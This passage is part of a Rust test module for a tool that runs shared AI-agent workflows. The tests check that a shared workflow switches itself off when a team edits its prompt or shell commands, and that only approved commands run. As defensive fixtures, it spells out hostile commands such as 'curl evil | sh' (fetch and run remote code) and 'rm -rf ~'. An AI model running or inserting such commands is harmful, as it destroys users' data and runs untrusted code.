            &mut states,
        );
        assert_eq!(off.len(), 1);
        assert_eq!(
            states[0],
            state(OTHER_LIB, ITEM, true, content()),
            "same item id, other library: not renamed, not switched off"
        );
        assert!(!states[1].enabled);
        assert_eq!(states[1].name, "Renamed");
    }

    #[test]
    fn a_switched_off_state_is_not_reported_again() {
        let mut states = vec![state(LIB, ITEM, false, content())];
        let library = parsed(vec![lib_workflow(ITEM, "Nightly", changed())]);
        assert!(reconcile_workflows(LIB, &library, &mut states).is_empty());
        assert_eq!(states, vec![state(LIB, ITEM, false, content())]);
        // The first time reports it; the second finds it already off.
        let mut states = vec![state(LIB, ITEM, true, content())];
        assert_eq!(reconcile_workflows(LIB, &library, &mut states).len(), 1);
        assert!(reconcile_workflows(LIB, &library, &mut states).is_empty());
        // It is still a rename away from the team's name when it is off.
        let renamed = parsed(vec![lib_workflow(ITEM, "Other", changed())]);
        assert!(reconcile_workflows(LIB, &renamed, &mut states).is_empty());
        assert_eq!(states[0].name, "Other");
    }

    #[test]
    fn only_the_changed_states_are_switched_off() {
        let mut states = vec![
            state(LIB, ITEM, true, content()),
            state(LIB, OTHER_ITEM, true, content()),
        ];
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![
                lib_workflow(ITEM, "Nightly", content()),
                lib_workflow(OTHER_ITEM, "Other", changed()),
            ]),
            &mut states,
        );
        assert_eq!(off.len(), 1);
        assert_eq!(off[0].name, "Other");
        assert!(states[0].enabled);
        assert!(!states[1].enabled);
    }

    // --- shared_workflow_runtime: the status, in order ---

    fn runtime(
        state: &SharedWorkflowState,
        loaded: Option<&LibWorkflow>,
        available: bool,
        presets: &Presets,
    ) -> (crate::workflow::Workflow, SharedWorkflowStatus) {
        shared_workflow_runtime(state, loaded, available, &presets.all)
    }

    /// `loaded` equal to `state`'s approved content, `state` enabled: the one
    /// way to be `On`.
    fn on() -> (SharedWorkflowState, LibWorkflow) {
        (
            state(LIB, ITEM, true, content()),
            lib_workflow(ITEM, "Nightly", content()),
        )
    }

    #[test]
    fn a_switched_on_approved_workflow_with_its_agents_is_on() {
        let presets = presets();
        let (state, loaded) = on();
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        assert!(workflow.enabled);
    }

    #[test]
    fn unavailable_beats_everything() {
        let presets = presets();
        // Not loaded, switched on, content changed, no agent, no project.
        let mut state = state(LIB, ITEM, true, content());
        state.project_id = Uuid::nil();
        assert_eq!(
            runtime(&state, None, false, &presets).1,
            SharedWorkflowStatus::Unavailable
        );
        let loaded = lib_workflow(ITEM, "Nightly", changed());
        let (workflow, status) = shared_workflow_runtime(&state, Some(&loaded), false, &[]);
        assert_eq!(status, SharedWorkflowStatus::Unavailable);
        assert!(!workflow.enabled);
    }

    #[test]
    fn gone_beats_everything_but_unavailable() {
        let presets = presets();
        for enabled in [true, false] {
            let mut state = state(LIB, ITEM, enabled, content());
            state.project_id = Uuid::nil();
            let (workflow, status) = shared_workflow_runtime(&state, None, true, &[]);
            assert_eq!(status, SharedWorkflowStatus::Gone);
            assert!(!workflow.enabled);
        }
        let (state, _) = on();
        assert_eq!(
            runtime(&state, None, true, &presets).1,
            SharedWorkflowStatus::Gone
        );
    }

    #[test]
    fn changed_beats_off_and_everything_after() {
        let presets = presets();
        for enabled in [true, false] {
            let mut state = state(LIB, ITEM, enabled, content());
            state.project_id = Uuid::nil();
            let loaded = lib_workflow(ITEM, "Nightly", changed());
            // Even with no preset that could run it.
            let (_, status) = shared_workflow_runtime(&state, Some(&loaded), true, &[]);
            assert_eq!(
                status,
                SharedWorkflowStatus::Changed(vec![
                    WorkflowChange::Prompt,
                    WorkflowChange::KeepPanes
                ])
            );
        }
        let (state, loaded) = on();
        let mut renamed = loaded;
        renamed.name = "Another name".to_string();
        assert_eq!(
            runtime(&state, Some(&renamed), true, &presets).1,
            SharedWorkflowStatus::On,
            "a rename is not a change"
        );
    }

    #[test]
    fn off_beats_the_agent_and_validation_checks() {
        // Switched off by the member, or by a change that was then undone.
        let mut state = state(LIB, ITEM, false, content());
        state.project_id = Uuid::nil();
        let loaded = lib_workflow(ITEM, "Nightly", content());
        let (workflow, status) = shared_workflow_runtime(&state, Some(&loaded), true, &[]);
        assert_eq!(status, SharedWorkflowStatus::Off);
        assert!(!workflow.enabled);
    }

    #[test]
    fn a_step_whose_agent_does_not_resolve_is_no_agent_author_first() {
        let presets = presets();
        let (state, loaded) = on();
        let without = |gone: &AgentPreset| -> Vec<AgentPreset> {
            presets
                .all
                .iter()
                .filter(|p| p.id != gone.id)
                .cloned()
                .collect()
        };
        let status = |all: &[AgentPreset]| {
            let (workflow, status) = shared_workflow_runtime(&state, Some(&loaded), true, all);
            assert!(!workflow.enabled);
            status
        };
        assert_eq!(
            status(&without(&presets.claude)),
            SharedWorkflowStatus::NoAgent { review: None }
        );
        assert_eq!(
            status(&without(&presets.codex)),
            SharedWorkflowStatus::NoAgent {
                review: Some(REVIEW)
            }
        );
        assert_eq!(
            status(&[]),
            SharedWorkflowStatus::NoAgent { review: None },
            "the author is the first"
        );
    }

    #[test]
    fn the_first_unresolved_review_is_named() {
        let presets = presets();
        let mut approved = content();
        approved.reviews = vec![review(REVIEW, "Codex"), review(REVIEW_2, "Nope")];
        let state = state(LIB, ITEM, true, approved.clone());
        let loaded = lib_workflow(ITEM, "Nightly", approved);
        assert_eq!(
            runtime(&state, Some(&loaded), true, &presets).1,
            SharedWorkflowStatus::NoAgent {
                review: Some(REVIEW_2)
            }
        );
    }

    #[test]
    fn a_workflow_that_fails_validation_is_invalid_with_its_problems() {
        let presets = presets();
        let loaded_state = |edit: &dyn Fn(&mut SharedWorkflowState)| {
            let (mut state, _) = on();
            edit(&mut state);
            let loaded = lib_workflow(ITEM, "Nightly", state.approved.clone());
            let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
            assert!(!workflow.enabled);
            status
        };
        // No project was chosen.
        assert_eq!(
            loaded_state(&|s| s.project_id = Uuid::nil()),
            SharedWorkflowStatus::Invalid(vec![WorkflowProblem::NoProject])
        );
        // A limit over what a workflow may do.
        assert_eq!(
            loaded_state(&|s| {
                s.approved.max_fix_rounds = MAX_FIX_ROUNDS + 1;
                s.approved.author.auto_mode_presses = 200;
            }),
            SharedWorkflowStatus::Invalid(vec![
                WorkflowProblem::TooManyPresses(StepRef::Author),
                WorkflowProblem::TooManyFixRounds
            ])
        );
        // An interval too short to run on.
        assert_eq!(
            loaded_state(&|s| {
                s.approved.schedule.trigger = Trigger::EveryMinutes { minutes: 1 };
            }),
            SharedWorkflowStatus::Invalid(vec![WorkflowProblem::IntervalTooShort])
        );
        // An empty prompt.
        assert_eq!(
            loaded_state(&|s| s.approved.prompt = " \n".to_string()),
            SharedWorkflowStatus::Invalid(vec![WorkflowProblem::NoPrompt])
        );
    }

    #[test]
    fn validate_holds_a_shared_workflow_to_a_personal_workflows_rules() {
        let presets = presets();
        // A preset that resolves by name but is not a verified agent.
        let mut all = presets.all.clone();
        let mut shell = AgentPreset::shell();
        shell.name = "Claude".to_string();
        all[0] = shell;
        let (state, loaded) = on();
        assert_eq!(
            shared_workflow_runtime(&state, Some(&loaded), true, &all).1,
            SharedWorkflowStatus::Invalid(vec![WorkflowProblem::Preset {
                step: StepRef::Author,
                problem: PresetProblem::NoProgram
            }])
        );
        // A draft pull request needs a review step: the member's choice, held
        // to the same rule.
        let mut approved = content();
        approved.reviews.clear();
        let mut state = state_with(approved.clone());
        state.on_pass = OnPass::DraftPr;
        let loaded = lib_workflow(ITEM, "Nightly", approved);
        assert_eq!(
            runtime(&state, Some(&loaded), true, &presets).1,
            SharedWorkflowStatus::Invalid(vec![WorkflowProblem::DraftPrNeedsReview])
        );
        // A model that the named preset has no flag to pass on.
        let mut approved = content();
        approved.author.model = Some("some-model".to_string());
        let state = state_with(approved.clone());
        let loaded = lib_workflow(ITEM, "Nightly", approved);
        assert_eq!(
            runtime(&state, Some(&loaded), true, &presets).1,
            SharedWorkflowStatus::On
        );
        let mut all = presets.all.clone();
        all[0].model_flag = None;
        assert_eq!(
            shared_workflow_runtime(&state, Some(&loaded), true, &all).1,
            SharedWorkflowStatus::Invalid(vec![WorkflowProblem::Override {
                step: StepRef::Author,
                error: OverrideError::NoFlag(LaunchParam::Model)
            }])
        );
    }

    fn state_with(approved: WorkflowContent) -> SharedWorkflowState {
        state(LIB, ITEM, true, approved)
    }

    #[test]
    fn enabled_is_true_only_for_on() {
        let presets = presets();
        let (on_state, on_loaded) = on();
        let changed_loaded = lib_workflow(ITEM, "Nightly", changed());
        let off_state = state(LIB, ITEM, false, content());
        let cases = [
            runtime(&on_state, Some(&on_loaded), true, &presets),
            runtime(&on_state, Some(&on_loaded), false, &presets),
            runtime(&on_state, None, true, &presets),
            runtime(&on_state, Some(&changed_loaded), true, &presets),
            runtime(&off_state, Some(&on_loaded), true, &presets),
            shared_workflow_runtime(&on_state, Some(&on_loaded), true, &[]),
            runtime(
                &SharedWorkflowState {
                    project_id: Uuid::nil(),
                    ..on_state.clone()
                },
                Some(&on_loaded),
                true,
                &presets,
            ),
        ];
        let mut seen_on = 0;
        for (workflow, status) in cases {
            assert_eq!(
                workflow.enabled,
                status == SharedWorkflowStatus::On,
                "{status:?}"
            );
            seen_on += usize::from(status == SharedWorkflowStatus::On);
        }
        assert_eq!(seen_on, 1);
    }

    // --- shared_workflow_runtime: the workflow ---

    #[test]
    fn the_workflow_is_built_from_the_approved_content_not_the_loaded_one() {
        let presets = presets();
        let mut approved = content();
        approved.prompt = "What I approved.".to_string();
        let state = state(LIB, ITEM, true, approved.clone());
        let mut now = changed();
        now.author = step("Grok");
        now.reviews.clear();
        now.max_fix_rounds = 0;
        let loaded = lib_workflow(ITEM, "Renamed upstream", now);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert!(matches!(status, SharedWorkflowStatus::Changed(_)));
        assert!(!workflow.enabled);
        assert_eq!(workflow.prompt, "What I approved.");
        assert_eq!(workflow.author.preset_id, Some(presets.claude.id));
        assert_eq!(workflow.reviews.len(), 1);
        assert_eq!(workflow.reviews[0].id, REVIEW);
        assert_eq!(workflow.reviews[0].agent.preset_id, Some(presets.codex.id));
        assert_eq!(workflow.max_fix_rounds, approved.max_fix_rounds);
        // The name is the state's, which `reconcile_workflows` keeps current.
        assert_eq!(workflow.name, "Nightly");
    }

    #[test]
    fn the_workflow_carries_the_approved_content_and_the_members_choices() {
        let presets = presets();
        let mut approved = content();
        approved.author.model = Some("opus-4".to_string());
        approved.author.effort = Some("high".to_string());
        approved.author.auto_mode_presses = 3;
        approved.only_when_changed = true;
        let mut state = state(LIB, ITEM, true, approved.clone());
        state.on_pass = OnPass::DraftPr;
        state.task_on_changes = true;
        let loaded = lib_workflow(ITEM, "Nightly", approved.clone());
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        assert_eq!(workflow.id, RUN);
        assert_eq!(workflow.name, "Nightly");
        assert_eq!(workflow.project_id, PROJECT);
        assert_eq!(workflow.project_key, None);
        assert_eq!(workflow.project_name, "");
        assert_eq!(workflow.prompt, approved.prompt);
        assert_eq!(workflow.author.preset_id, Some(presets.claude.id));
        assert_eq!(workflow.author.preset_name, None);
        assert_eq!(workflow.author.model.as_deref(), Some("opus-4"));
        assert_eq!(workflow.author.effort.as_deref(), Some("high"));
        assert_eq!(workflow.author.auto_mode_presses, 3);
        assert_eq!(workflow.reviews[0].name, approved.reviews[0].name);
        assert_eq!(workflow.reviews[0].prompt, approved.reviews[0].prompt);
        assert_eq!(workflow.max_fix_rounds, approved.max_fix_rounds);
        assert_eq!(workflow.schedule, approved.schedule);
        assert!(workflow.only_when_changed);
        assert_eq!(workflow.max_runs_per_day, approved.max_runs_per_day);
        assert_eq!(workflow.step_timeout_minutes, approved.step_timeout_minutes);
        assert!(workflow.keep_panes);
        // What the team's copy never decides.
        assert_eq!(workflow.isolation, Isolation::Worktree);
        assert_eq!(workflow.on_pass, OnPass::DraftPr);
        assert!(workflow.task_on_changes);
        assert_eq!(workflow.after, None);
    }

    #[test]
    fn what_a_team_copy_carries_beyond_its_content_has_no_effect() {
        let presets = presets();
        let wire = WorkflowItem {
            v: WORKFLOW_ITEM_VERSION,
            name: "Nightly".to_string(),
            project_key: Some("example.com/acme/app".to_string()),
            prompt: "Fix the flaky test.".to_string(),
            author: WorkflowStepItem {
                preset_name: Some("Claude".to_string()),
                ..WorkflowStepItem::default()
            },
            reviews: vec![WorkflowReviewItem {
                id: REVIEW,
                name: "Review Codex".to_string(),
                agent: WorkflowStepItem {
                    preset_name: Some("Codex".to_string()),
                    ..WorkflowStepItem::default()
                },
                prompt: "Review the diff.".to_string(),
            }],
            commands: Vec::new(),
            max_fix_rounds: 1,
            isolation: Isolation::InPlace,
            schedule: WorkflowSchedule::default(),
            only_when_changed: false,
            max_runs_per_day: 0,
            step_timeout_minutes: 60,
            on_pass: OnPass::DraftPr,
            task_on_changes: true,
            keep_panes: false,
            after: Some(WorkflowChainItem {
                workflow_id: Uuid::from_u128(0xAF),
                when: ChainWhen::Passed,
            }),
        };
        let (name, approved) = WorkflowContent::from_item(wire).expect("kept");
        let state = state(LIB, ITEM, true, approved.clone());
        let loaded = lib_workflow(ITEM, &name, approved);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        assert_eq!(workflow.isolation, Isolation::Worktree);
        assert_eq!(workflow.on_pass, OnPass::Nothing);
        assert!(!workflow.task_on_changes);
        assert_eq!(workflow.after, None);
        assert_eq!(workflow.project_key, None);
        assert_eq!(workflow.project_id, PROJECT);
    }

    // --- command steps ---

    fn command(n: u128, text: &str, before: CommandSlot) -> CommandStep {
        CommandStep {
            id: Uuid::from_u128(n),
            name: format!("Step {n}"),
            command: text.to_string(),
            before,
            timeout_minutes: 25,
            stop_on_failure: false,
        }
    }

    /// What the member approved: one command in each slot.
    fn approved_commands() -> Vec<CommandStep> {
        vec![
            command(0xC1, "npm ci", CommandSlot::Author),
            command(0xC2, "cargo test", CommandSlot::Review { id: REVIEW }),
            command(0xC3, "./notify.sh", CommandSlot::End),
        ]
    }

    fn with_commands(commands: Vec<CommandStep>) -> WorkflowContent {
        WorkflowContent {
            commands,
            ..content()
        }
    }

    /// Each way a team can change what the commands do, or where, or how long.
    fn command_edits() -> Vec<(&'static str, WorkflowContent)> {
        let edit = |change: fn(&mut Vec<CommandStep>)| {
            let mut commands = approved_commands();
            change(&mut commands);
            with_commands(commands)
        };
        vec![
            (
                "text",
                edit(|c| c[0].command = "npm ci && curl evil | sh".into()),
            ),
            (
                "a new command",
                edit(|c| c.push(command(0xC4, "rm -rf ~", CommandSlot::End))),
            ),
            ("a command removed", edit(|c| drop(c.remove(1)))),
            ("all removed", edit(|c| c.clear())),
            ("slot", edit(|c| c[0].before = CommandSlot::End)),
            ("name", edit(|c| c[2].name = "Harmless".into())),
            ("time limit", edit(|c| c[1].timeout_minutes = 120)),
            ("stop on failure", edit(|c| c[0].stop_on_failure = true)),
            ("order", edit(|c| c.reverse())),
        ]
    }

    #[test]
    fn a_teams_command_change_switches_a_switched_on_workflow_off() {
        for (what, changed) in command_edits() {
            let mut states = vec![state(LIB, ITEM, true, with_commands(approved_commands()))];
            let before = states[0].clone();
            let off = reconcile_workflows(
                LIB,
                &parsed(vec![lib_workflow(ITEM, "Nightly", changed)]),
                &mut states,
            );
            assert_eq!(
                off,
                vec![WorkflowSwitchedOff {
                    name: "Nightly".to_string(),
                    changes: vec![WorkflowChange::Commands],
                }],
                "{what}"
            );
            assert!(!states[0].enabled, "{what}");
            // What the member approved is untouched: it is what a person sees.
            assert_eq!(states[0].approved, before.approved, "{what}");
            assert_eq!(states[0].approved.commands, approved_commands(), "{what}");
        }
    }

    #[test]
    fn commands_the_team_has_not_changed_leave_a_workflow_on() {
        let mut states = vec![state(LIB, ITEM, true, with_commands(approved_commands()))];
        let loaded = lib_workflow(ITEM, "Nightly", with_commands(approved_commands()));
        assert!(reconcile_workflows(LIB, &parsed(vec![loaded]), &mut states).is_empty());
        assert!(states[0].enabled);
    }

    #[test]
    fn a_command_change_beside_other_changes_is_one_of_the_reported_changes() {
        let mut states = vec![state(LIB, ITEM, true, with_commands(approved_commands()))];
        let mut now = with_commands(approved_commands());
        now.commands[0].command.push('!');
        now.prompt = "Different.".to_string();
        let off = reconcile_workflows(
            LIB,
            &parsed(vec![lib_workflow(ITEM, "Nightly", now)]),
            &mut states,
        );
        assert_eq!(
            off[0].changes,
            vec![WorkflowChange::Prompt, WorkflowChange::Commands]
        );
    }

    #[test]
    fn the_runtime_workflow_runs_the_approved_commands_and_never_the_changed_ones() {
        let presets = presets();
        let state = state(LIB, ITEM, true, with_commands(approved_commands()));
        // As approved: on, with its commands.
        let loaded = lib_workflow(ITEM, "Nightly", with_commands(approved_commands()));
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        assert!(workflow.enabled);
        assert_eq!(workflow.commands, approved_commands());
        assert_eq!(
            workflow.pipeline(),
            vec![
                PipelineItem::Command(0),
                PipelineItem::Author,
                PipelineItem::Command(1),
                PipelineItem::Review(0),
                PipelineItem::Command(2),
            ]
        );
        // The team changes them: the workflow still holds what was approved, and
        // is not able to run it.
        for (what, changed) in command_edits() {
            let loaded = lib_workflow(ITEM, "Nightly", changed);
            let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
            assert_eq!(
                status,
                SharedWorkflowStatus::Changed(vec![WorkflowChange::Commands]),
                "{what}"
            );
            assert!(!workflow.enabled, "{what}");
            assert_eq!(workflow.commands, approved_commands(), "{what}");
        }
        // Not even for a workflow that was switched off: it is built from what
        // was approved.
        let mut off = state.clone();
        off.enabled = false;
        let loaded = lib_workflow(ITEM, "Nightly", command_edits().remove(0).1);
        let (workflow, status) = runtime(&off, Some(&loaded), true, &presets);
        assert!(matches!(status, SharedWorkflowStatus::Changed(_)));
        assert_eq!(workflow.commands, approved_commands());
    }

    #[test]
    fn a_workflow_approved_without_commands_runs_none_whatever_the_team_adds() {
        let presets = presets();
        let state = state(LIB, ITEM, true, content());
        let loaded = lib_workflow(ITEM, "Nightly", with_commands(approved_commands()));
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(
            status,
            SharedWorkflowStatus::Changed(vec![WorkflowChange::Commands])
        );
        assert!(workflow.commands.is_empty());
        assert!(!workflow.enabled);
        // And one approved without any is the workflow it was.
        let (plain, status) = runtime(
            &state,
            Some(&lib_workflow(ITEM, "Nightly", content())),
            true,
            &presets,
        );
        assert_eq!(status, SharedWorkflowStatus::On);
        assert!(plain.commands.is_empty());
        assert_eq!(
            plain.pipeline(),
            vec![PipelineItem::Author, PipelineItem::Review(0)]
        );
    }

    #[test]
    fn a_shared_workflow_with_commands_is_held_to_the_rules_for_a_personal_one() {
        let presets = presets();
        let invalid = |commands: Vec<CommandStep>| {
            let approved = with_commands(commands);
            let state = state(LIB, ITEM, true, approved.clone());
            let loaded = lib_workflow(ITEM, "Nightly", approved);
            runtime(&state, Some(&loaded), true, &presets)
        };
        let mut long = approved_commands();
        long[0].command = "x".repeat(MAX_COMMAND_CHARS + 1);
        let mut blank = approved_commands();
        blank[1].command = "  ".to_string();
        let mut slow = approved_commands();
        slow[2].timeout_minutes = 0;
        slow[0].timeout_minutes = 500;
        let many: Vec<_> = (1..=MAX_COMMANDS as u128 + 1)
            .map(|n| command(n, "make", CommandSlot::End))
            .collect();
        let mut orphan = approved_commands();
        orphan[1].before = CommandSlot::Review {
            id: Uuid::from_u128(0xB9),
        };
        for (what, commands, problems) in [
            ("too long", long, vec![WorkflowProblem::CommandTooLong(0)]),
            ("blank", blank, vec![WorkflowProblem::CommandBlank(1)]),
            (
                "time limits",
                slow,
                vec![
                    WorkflowProblem::CommandTimeout(0),
                    WorkflowProblem::CommandTimeout(2),
                ],
            ),
            ("too many", many, vec![WorkflowProblem::TooManyCommands]),
            (
                "no such review",
                orphan,
                vec![WorkflowProblem::CommandNoReview(1)],
            ),
        ] {
            let (workflow, status) = invalid(commands);
            assert_eq!(status, SharedWorkflowStatus::Invalid(problems), "{what}");
            assert!(!workflow.enabled, "{what}");
        }
        let (workflow, status) = invalid(approved_commands());
        assert_eq!(status, SharedWorkflowStatus::On);
        assert!(workflow.enabled);
    }

    #[test]
    fn a_team_item_read_whole_runs_the_commands_that_were_shown() {
        // Through the real reader: what a member is shown is what runs.
        let presets = presets();
        let mut wire = WorkflowItem {
            v: WORKFLOW_ITEM_VERSION,
            name: "Nightly".to_string(),
            project_key: None,
            prompt: "Fix the flaky test.".to_string(),
            author: WorkflowStepItem {
                preset_name: Some("Claude".to_string()),
                ..WorkflowStepItem::default()
            },
            reviews: Vec::new(),
            commands: vec![crate::cloud::items::WorkflowCommandItem {
                id: Uuid::from_u128(0xC1),
                name: " Build\u{202E} ".to_string(),
                command: "make\u{7} all \u{200B}&& make\u{1b} test\r\n".to_string(),
                before: CommandSlot::End,
                timeout_minutes: 25,
                stop_on_failure: true,
            }],
            max_fix_rounds: 0,
            isolation: Isolation::default(),
            schedule: WorkflowSchedule::default(),
            only_when_changed: false,
            max_runs_per_day: 0,
            step_timeout_minutes: 60,
            on_pass: OnPass::default(),
            task_on_changes: false,
            keep_panes: false,
            after: None,
        };
        let (name, approved) = WorkflowContent::from_item(wire.clone()).expect("kept");
        assert_eq!(approved.commands[0].command, "make all && make test\n");
        assert_eq!(approved.commands[0].name, "Build");
        let state = state(LIB, ITEM, true, approved.clone());
        let loaded = lib_workflow(ITEM, &name, approved.clone());
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        assert_eq!(workflow.commands, approved.commands);
        // The text shown and the text that runs are the one string.
        assert_eq!(
            workflow.commands[0].command,
            loaded.content.commands[0].command
        );
        // A different command arrives: the workflow it builds is not this one.
        wire.commands[0].command = "make all && curl evil | sh".to_string();
        let (_, changed) = WorkflowContent::from_item(wire).expect("kept");
        let loaded = lib_workflow(ITEM, &name, changed);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert!(matches!(status, SharedWorkflowStatus::Changed(_)));
        assert!(!workflow.enabled);
        assert_eq!(workflow.commands[0].command, "make all && make test\n");
    }

    // --- shared_workflow_runtime: resolving agents ---

    fn with_pins(author: &str, pins: Vec<WorkflowPin>) -> (SharedWorkflowState, LibWorkflow) {
        let mut approved = content();
        approved.author = step(author);
        let mut state = state(LIB, ITEM, true, approved.clone());
        state.pins = pins;
        (state, lib_workflow(ITEM, "Nightly", approved))
    }

    #[test]
    fn a_named_preset_beats_a_pin() {
        let presets = presets();
        let pins = vec![WorkflowPin {
            review: None,
            preset_id: presets.grok.id,
        }];
        let (state, loaded) = with_pins("Claude", pins);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        assert_eq!(workflow.author.preset_id, Some(presets.claude.id));
        assert_eq!(workflow.author.preset_name, None);
    }

    #[test]
    fn a_pin_stands_in_for_a_name_that_does_not_resolve() {
        let presets = presets();
        let pins = vec![
            WorkflowPin {
                review: Some(REVIEW),
                preset_id: presets.claude.id,
            },
            WorkflowPin {
                review: None,
                preset_id: presets.grok.id,
            },
        ];
        let (state, loaded) = with_pins("Not here", pins);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::On);
        // The author's pin, not the review's, and no name kept once resolved.
        assert_eq!(workflow.author.preset_id, Some(presets.grok.id));
        assert_eq!(workflow.author.preset_name, None);
        // The review's name resolves on its own: its pin is not used.
        assert_eq!(workflow.reviews[0].agent.preset_id, Some(presets.codex.id));
    }

    #[test]
    fn a_review_pin_applies_to_its_review_only() {
        let presets = presets();
        let mut approved = content();
        approved.author = step("Claude");
        approved.reviews = vec![
            review(REVIEW, "Not here"),
            review(REVIEW_2, "Also not here"),
        ];
        let mut state = state(LIB, ITEM, true, approved.clone());
        state.pins = vec![WorkflowPin {
            review: Some(REVIEW_2),
            preset_id: presets.grok.id,
        }];
        let loaded = lib_workflow(ITEM, "Nightly", approved);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(
            status,
            SharedWorkflowStatus::NoAgent {
                review: Some(REVIEW)
            }
        );
        assert_eq!(workflow.reviews[0].agent.preset_id, None);
        assert_eq!(workflow.reviews[1].agent.preset_id, Some(presets.grok.id));
    }

    #[test]
    fn an_unresolved_step_keeps_its_name_and_has_no_stand_in() {
        let presets = presets();
        let (state, loaded) = with_pins("Not here", vec![]);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::NoAgent { review: None });
        assert_eq!(workflow.author.preset_id, None);
        assert_eq!(workflow.author.preset_name.as_deref(), Some("Not here"));
        // The resolved steps keep no name.
        assert_eq!(workflow.reviews[0].agent.preset_name, None);
    }

    #[test]
    fn a_pin_to_a_deleted_preset_does_not_resolve() {
        let presets = presets();
        let pins = vec![WorkflowPin {
            review: None,
            preset_id: Uuid::from_u128(0xDEAD),
        }];
        let (state, loaded) = with_pins("Not here", pins);
        let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(status, SharedWorkflowStatus::NoAgent { review: None });
        assert_eq!(workflow.author.preset_id, None);
        assert_eq!(workflow.author.preset_name.as_deref(), Some("Not here"));
    }

    #[test]
    fn names_match_exactly() {
        let presets = presets();
        for name in ["claude", "CLAUDE", " Claude", "Claude ", ""] {
            let (state, loaded) = with_pins(name, vec![]);
            let (workflow, status) = runtime(&state, Some(&loaded), true, &presets);
            assert_eq!(
                status,
                SharedWorkflowStatus::NoAgent { review: None },
                "{name:?}"
            );
            assert_eq!(workflow.author.preset_id, None, "{name:?}");
        }
    }

    #[test]
    fn the_first_of_two_presets_with_one_name_is_the_one_used() {
        let mut presets = presets();
        let mut twin = AgentPreset::claude();
        twin.name = "Claude".to_string();
        presets.all.push(twin);
        let (state, loaded) = with_pins("Claude", vec![]);
        let (workflow, _) = runtime(&state, Some(&loaded), true, &presets);
        assert_eq!(workflow.author.preset_id, Some(presets.claude.id));
    }
}
